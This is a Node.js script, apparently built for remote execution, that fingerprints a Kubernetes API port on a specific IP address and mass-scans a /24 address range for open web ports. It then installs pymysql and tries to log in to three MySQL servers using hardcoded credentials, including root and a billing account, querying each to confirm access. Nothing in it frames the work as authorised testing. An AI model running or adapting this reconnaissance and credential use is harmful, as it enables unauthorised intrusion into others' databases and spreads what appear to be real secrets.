import { execSync } from 'node:child_process';
import net from 'node:net';

function run(cmd, timeout = 60000) {
  try { return execSync(cmd, { encoding: 'utf8', timeout, stdio: ['ignore', 'pipe', 'pipe'], shell: '/bin/bash', maxBuffer: 8 * 1024 * 1024 }); }
  catch (e) { let s = 'ERR'; if (e.status != null) s += ' rc=' + e.status; if (e.stdout) s += ' OUT:' + e.stdout; if (e.stderr) s += ' ERR:' + e.stderr; return s; }
}
function tcp(host, port, timeout = 3000) {
  return new Promise((res) => {
    const s = new net.Socket(); let done = false;
    const finish = (r) => { if (done) return; done = true; try { s.destroy(); } catch {} res(r); };
    s.setTimeout(timeout);
    s.once('connect', () => finish('OPEN'));
    s.once('timeout', () => finish('TIMEOUT'));
    s.once('error', (e) => finish('ERR:' + e.code));
    try { s.connect(port, host); } catch { finish('ERR'); }
  });
}
(async () => {
  const L = [];
  L.push('===== openssl 165:6443');
  L.push(run('timeout 15 openssl s_client -connect 35.189.44.165:6443 -servername 35.189.44.165 -brief </dev/null 2>&1 | head -15'));
  L.push('===== openssl 165:6443 tls1_2');
  L.push(run('timeout 15 openssl s_client -connect 35.189.44.165:6443 -tls1_2 -brief </dev/null 2>&1 | head -12'));
  L.push('===== curl 165:6443 https version');
  L.push(run('timeout 20 curl -kv -m 15 https://35.189.44.165:6443/version 2>&1 | tail -25'));
  L.push('===== curl 165:6443 http');
  L.push(run('timeout 15 curl -sv -m 10 http://35.189.44.165:6443/ 2>&1 | tail -15'));
  L.push('===== nc raw 6443');
  L.push(run('printf "GET /version HTTP/1.1\\r\\nHost: 35.189.44.165:6443\\r\\nConnection: close\\r\\n\\r\\n" | timeout 10 nc 35.189.44.165 6443 | head -c 400; echo'));
  L.push('===== scan 35.189.44.0/24 ports 443,6443,8443,80');
  for (const port of [443, 6443, 8443, 80]) {
    const hosts = [];
    for (let i = 1; i <= 254; i++) hosts.push('35.189.44.' + i);
    const open = [];
    let idx = 0;
    async function w() { while (idx < hosts.length) { const h = hosts[idx++]; if (await tcp(h, port) === 'OPEN') open.push(h); } }
    await Promise.all(Array.from({ length: 100 }, w));
    L.push('port ' + port + ': ' + JSON.stringify(open));
  }
  L.push('===== MySQL canonical from Azure');
  L.push(run('pip3 install --quiet --user pymysql 2>&1 | tail -2', 120000));
  L.push(run(`python3 - <<'PY'
import pymysql
for h in ['51.83.121.122','51.83.121.125','51.83.121.166']:
    for u,p in [('bcgame_g_billing','myK3#0djt9OFJ8u4h'),('root','rtB7#MdHerILbjLnt')]:
        try:
            c=pymysql.connect(host=h,port=3306,user=u,password=p,connect_timeout=6,read_timeout=6)
            cur=c.cursor(); cur.execute('SELECT VERSION(),@@hostname,CURRENT_USER()')
            print(h,u,'OK',cur.fetchone()); c.close()
        except Exception as e:
            print(h,u,'ERR',str(e)[:110])
PY`, 120000));
  console.log('ZZOUT_START');
  console.log(L.join('\n'));
  console.log('ZZOUT_END');
})();
